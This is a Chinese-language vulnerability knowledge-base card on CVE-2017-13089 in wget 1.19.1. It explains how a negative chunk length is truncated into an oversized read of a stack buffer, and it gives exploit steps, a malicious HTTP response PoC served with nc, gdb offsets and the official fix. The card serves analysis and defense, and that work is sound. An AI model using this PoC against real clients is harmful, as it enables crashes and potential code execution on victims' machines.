---
id: binary-pwn-stack-wget-negative-chunk-length-int-truncation
title: wget chunked 响应负块长度整数截断：read 0x1000 字节写爆 513 字节栈缓冲区并覆盖返回地址（CVE-2017-13089）
type: scenario
domain: binary
path: binary/pwn/stack
technique: wget-negative-chunk-size-int-truncation-stack-overflow
tags:
- pwn
- stack-overflow
- integer-truncation
- wget
- cve-2017-13089
- http-client
- chunked
- canary
cve:
- CVE-2017-13089
severity: high
confidence: high
status: verified
created: '2026-12-14'
updated: '2026-12-14'
affected_versions: wget 1.19.1
verification:
  verified_by: V1206
  verified_at: '2026-12-14T02:33:06+08:00'
  notes: 已对照原文与10张截图核对：负 chunk 长度经 MIN 与 int 截断为 0x1000、buf 到返回地址距离 0x88、0x4141 覆盖、官方负值补丁均一致；affected_versions wget 1.19.1 与原文一致。
url: /docs/binary/pwn/stack/binary-pwn-stack-wget-negative-chunk-length-int-truncation/
draft: false
kb_aliases:
- CVE-2017-13089
- wget 栈溢出
- skip_short_body 溢出
- 负 chunk 长度绕过 MIN
- chunk 长度整数截断
- strtol 负数栈溢出
---

## 一句话结论

wget 1.19.1 在处理 401 + `Transfer-Encoding: chunked` 响应时，`skip_short_body` 用 `strtol(line, &endl, 16)` 解析 chunk 长度却不检查负值：负的 `remaining_chunk_size` 经 `MIN(remaining_chunk_size, SKIP_SIZE)` 后仍是负数，但传给 `fd_read(int bufsize)` 时被截断成 32 位的 `0x1000`，于是 `read(fd, dlbuf, 0x1000)` 把最多 4KB 攻击者数据写入仅 513 字节的栈缓冲区 `dlbuf`，覆盖栈帧返回地址；该版本默认构建开启栈保护时先触发 `*** stack smashing detected ***` 崩溃，gdb 中可见返回地址已被 `0x4141414141414141` 覆盖。

## 原理

- **触发路径**：`http.c` 中收到 `HTTP_STATUS_UNAUTHORIZED`（401）且 WARC 未启用时，若 `keep_alive && !head_only`，调用 `skip_short_body(sock, contlen, chunked_transfer_encoding)` 去"跳过"响应体。
- **chunk 长度解析**：chunked 分支用 `fd_read_line(fd)` 读长度行，`strtol(line, &endl, 16)` 转成 `wgint`（64 位有符号）。攻击者提供 `-0xFFFFF000`，得到 `remaining_chunk_size = 0xFFFFFFFF00001000`（-4294963200）；`remaining_chunk_size == 0` 的判断放行。
- **MIN 比较不生效**：`contlen = MIN(remaining_chunk_size, SKIP_SIZE)`，`MIN(a,b)` 为 `(a<b)?a:b`，负数小于 512，于是 `contlen` 仍是那个负的 64 位值——负值没有在比较中被拦截。
- **窄类型截断**：`fd_read(fd, dlbuf, MIN(contlen, SKIP_SIZE), -1)` 的第三参数声明为 `int bufsize`，64 位负值被截断为低 32 位 `0x00001000`（4096，正数）。`sock_read` 最终 `read(fd, buf, bufsize)` 以 0x1000 为长度，把攻击者控制的数据写进 `skip_short_body` 栈帧里 `char dlbuf[SKIP_SIZE + 1]`（513 字节）。
- **返回地址覆盖**：gdb 中 `buf` 到 `$rbp+8` 距离 0x88，溢出数据越过 dlbuf、canary 与 saved rbp 后把返回地址写成 `0x4141...`；本次复现构建带栈保护，进程在函数返回前因 canary 被破坏而 abort（`stack smashing detected`），若目标无栈保护或 canary 可泄露/绕过，则直接控制返回地址。
- **根因**：带符号解析出的长度未经 `<= 0` 校验就参与比较，比较结果又以窄类型隐式转换进入 `read` 长度——"校验用的宽度"与"使用时的宽度"不一致，是典型的整数截断链。

## 触发条件

- wget 1.19.1（原文复现版本）；
- 攻击者控制或劫持 HTTP 服务端，返回 `401 Not Authorized`、`Transfer-Encoding: chunked`、`Connection: keep-alive`，chunk 长度行可被 `strtol` 解析为负数（如 `-0xFFFFF000`）；
- 客户端非 head_only、WARC 未启用，走 `skip_short_body` 分支；
- 受害客户端主动请求该服务器（钓鱼链接、镜像源、被劫持更新源等）。

## 利用步骤

1. 搭建/控制 HTTP 服务端，准备响应体：状态行 401，头含 `Transfer-Encoding: chunked` 与 `Connection: keep-alive`，空行后先给负的 chunk 长度行（如 `-0xFFFFF000`），随后是大量 `A`（填充到覆盖返回地址），最后给 `0` 结束块。
2. `nc -lp 12667 < poc` 监听，诱导/使受害者执行 `wget http://<server>:12667/`。
3. wget 进入 `skip_short_body`，`strtol` 解析负数 → `MIN` 保留负值 → `fd_read` 截断为 0x1000 → `read` 溢出 `dlbuf`。
4. gdb 验证：`b skip_short_body`，执行 `fd_read_line` 后看 `line` 指向负数字符串；`strtol` 后 `remaining_chunk_size = 0xffffffff00001000`；`fd_read` 第三参数 `rdx = 0x1000`；溢出后 `x/gx $rbp+8` 为 `0x4141414141414141`。
5. 目标若带 canary，需先泄露 canary 或寻找无保护构建；文章复现止于 stack smashing 崩溃，未完成 RCE。

## PoC

恶意 HTTP 响应（`poc` 文件，`A` 段按需加长）：

```
HTTP/1.1 401 Not Authorized
Content-Type: text/plain; charset=UTF-8
Transfer-Encoding: chunked
Connection: keep-alive

-0xFFFFF000
AAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAA...(大量 A，覆盖到返回地址)
0
```

```bash
nc -lp 12667 < poc
# 受害端：
wget http://127.0.0.1:12667/
# 复现输出：*** stack smashing detected ***: ./wget terminated
```

本地复现需编译 wget 1.19.1（`./configure --prefix=$PWD/build/ && make`）；gdb 断点 `b skip_short_body`。

## 变体与关联

- 同类整数截断模式可出现在任何"带符号解析长度 + MIN/MAX 比较 + 窄类型参数"的协议解析器（HTTP chunk、Content-Length、SMTP/RTSP 长度字段等），审计时关注 `strtol/atoi` 结果进入 `read/memcpy` 前的符号与宽度检查。
- 关联 `binary/pwn/stack` 下其他 HTTP 客户端/服务端栈溢出卡：本卡特征是无须溢出算术，仅靠"负值合法 + 截断"拿到超长 read。
- CVE-2017-13089 与同批 wget 漏洞（如 CVE-2017-13090，`retr.c` 的 fd_read 堆溢出）常成对出现，可一并排查。

## 检测与防御

- 官方补丁：解析 chunk 长度后 `if (remaining_chunk_size < 0) return false;`，负数直接关闭连接；
- 长度字段统一用无符号宽类型校验后再做范围检查（`> 阈值` 直接拒绝），转换到窄类型前显式判断 `0 <= v <= INT_MAX`；
- 构建时开启 `-fstack-protector-strong` 与 `_FORTIFY_SOURCE`（本次复现即因栈保护而止于崩溃）；
- 不要把网络可控长度直接传给向固定栈缓冲区写入的 `read`，改为堆缓冲区或分块读取。
